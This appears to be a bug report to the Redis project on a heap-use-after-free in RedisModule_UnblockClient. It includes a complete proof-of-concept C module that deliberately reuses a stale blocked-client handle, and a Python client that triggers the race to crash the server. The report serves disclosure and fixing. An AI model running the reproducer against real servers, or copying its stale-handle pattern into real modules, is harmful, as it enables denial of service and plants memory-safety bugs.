**Describe the bug**

Redis core triggers a **heap-use-after-free (UAF)** in the Modules API path `RedisModule_UnblockClient()` (`RM_UnblockClient` in `src/module.c`) when a module keeps a `RedisModuleBlockedClient *` handle and later calls `RedisModule_UnblockClient(bc, ...)` from a background thread **after the client disconnected and the main thread already freed `bc`**.

This manifests as a server crash (DoS) under AddressSanitizer, and is undefined behavior in non-sanitized builds.

Key points:
- Affected API: `RedisModule_UnblockClient(RedisModuleBlockedClient *bc, void *privdata)`
- Affected core code: `RM_UnblockClient()` / `moduleUnblockClientByHandle()` / `moduleHandleBlockedClients()`
- Trigger condition: module blocks a client (e.g., `RedisModule_BlockClientOnKeys`), client disconnects, module thread later unblocks using a stale `bc`.

**To reproduce**

This report assumes you have:
- a Redis source checkout (or your Redis repo) at `<REDIS_SRC>`

Reproduction uses a real TCP client that sends a module command and then disconnects immediately.

1) Build Redis with ASan (tested on `unstable`):

```bash
cd <REDIS_SRC>
make -j"$(nproc)" SANITIZER=address
```

2) Create a minimal reproducer module (save as `repro_module.c` next to your Redis checkout, or anywhere convenient):

```c
#include "redismodule.h"
#include <pthread.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
 
/* Dummy timeout callback required by RM_UnblockClient when blocked_on_keys=1. */
static int DummyTimeout(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    REDISMODULE_NOT_USED(argv);
    REDISMODULE_NOT_USED(argc);
    RedisModule_ReplyWithNull(ctx);
    return REDISMODULE_OK;
}
 
static void *RaceThread(void *arg) {
    RedisModuleBlockedClient *bc = (RedisModuleBlockedClient *)arg;
    fprintf(stderr, "Thread starting for bc %p\n", bc);
    /* Give time for: client disconnect -> main thread cleanup -> bc freed. */
    usleep(200 * 1000); /* 200ms */
    fprintf(stderr, "Thread calling UnblockClient for bc %p\n", bc);
    RedisModule_UnblockClient(bc, NULL); /* UAF: bc may already be freed */
    return NULL;
}
 
static int RaceCommand(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc != 2) return RedisModule_WrongArity(ctx);
    RedisModuleString *key = argv[1];
 
    /* Block the client on keys, obtain bc handle. */
    RedisModuleBlockedClient *bc =
        RedisModule_BlockClientOnKeys(ctx, NULL, DummyTimeout, NULL, 0, &key, 1, NULL);
 
    pthread_t tid;
    int err = pthread_create(&tid, NULL, RaceThread, bc);
    if (err != 0) {
        char buf[128];
        snprintf(buf, sizeof(buf), "pthread_create failed: %s", strerror(err));
        return RedisModule_ReplyWithError(ctx, buf);
    }
    pthread_detach(tid);
    return REDISMODULE_OK;
}
 
int RedisModule_OnLoad(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    REDISMODULE_NOT_USED(argv);
    REDISMODULE_NOT_USED(argc);
    if (RedisModule_Init(ctx, "race", 1, REDISMODULE_APIVER_1) == REDISMODULE_ERR)
        return REDISMODULE_ERR;
    if (RedisModule_CreateCommand(ctx, "race.trigger", RaceCommand, "write", 1, 1, 1) ==
        REDISMODULE_ERR)
        return REDISMODULE_ERR;
    return REDISMODULE_OK;
}
```

3) Compile the module (ensure it can include `<REDIS_SRC>/src/redismodule.h`):

```bash
gcc -fPIC -shared -o repro_module.so repro_module.c -I "<REDIS_SRC>/src" -lpthread
```

4) Start `redis-server` with ASan build and load the module:

```bash
"<REDIS_SRC>/src/redis-server" --daemonize no --protected-mode no --loadmodule "$(pwd)/repro_module.so" 2>redis.log
```

5) In a separate terminal, run a minimal raw-socket client that sends the command and disconnects immediately.
Save as `repro_client.py`:

```python
import socket
import time
 
def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("127.0.0.1", 6379))
    # RESP: race.trigger foo
    s.sendall(b"*2\r\n$12\r\nrace.trigger\r\n$3\r\nfoo\r\n")
    # Short delay to increase likelihood the command has blocked.
    time.sleep(0.00005)
    s.close()
 
if __name__ == "__main__":
    main()
```

Run it multiple times (the module spawns a background thread per call):

```bash
python3 repro_client.py
python3 repro_client.py
python3 repro_client.py
```

What the reproducer does (minimal behavior):
- Module command `race.trigger <key>` calls `RedisModule_BlockClientOnKeys(...)` and gets a `RedisModuleBlockedClient *bc`.
- Module spawns a `pthread` that sleeps briefly and then calls `RedisModule_UnblockClient(bc, NULL)`.
- Client disconnects immediately after sending the command (raw socket `close()`).
- Main thread processes blocked clients and frees `bc`.
- Background thread later dereferences `bc` inside `RM_UnblockClient()` → UAF.

6) Inspect server stderr / `redis.log` for the ASan report:

```bash
grep -n "ERROR: AddressSanitizer: heap-use-after-free\\|SUMMARY: AddressSanitizer" -n redis.log
```

**Expected behavior**

Redis should **not dereference a freed `RedisModuleBlockedClient *`** even if a module calls `RedisModule_UnblockClient()` after the client disconnect cleanup path ran.

Possible acceptable outcomes (depending on intended API contract):
- Return an error (e.g., `REDISMODULE_ERR`) when `bc` is stale/invalid, without crashing.
- Make stale handles fail safely (e.g., generation/validity check), rather than use-after-free.

**Additional information**

- Tested Redis:
  - Branch: `unstable`
  - Commit: `16068d6b6312bdd6c191afbed703b2296df4909b`
  - Build: `SANITIZER=address`
- Repro artifacts:
  - Provided inline in this report as `repro_module.c` and `repro_client.py` (copy/paste).

ASan evidence (single report includes alloc/free/use chain):
- **Use**: `RM_UnblockClient` (`src/module.c:8507`) from module thread
- **Free**: `moduleHandleBlockedClients` (`src/module.c:8649`) in main thread
- **Alloc**: `moduleBlockClient` (`src/module.c:8033`) in main thread

Note on triggerability / threat model:
- Loading a module is typically an admin action, but once such a module is loaded, **an unprivileged client can trigger the crash** by executing the module command and disconnecting immediately.
- Non-ASan builds may not crash reliably (still UB); ASan makes the bug deterministic and provides proof.

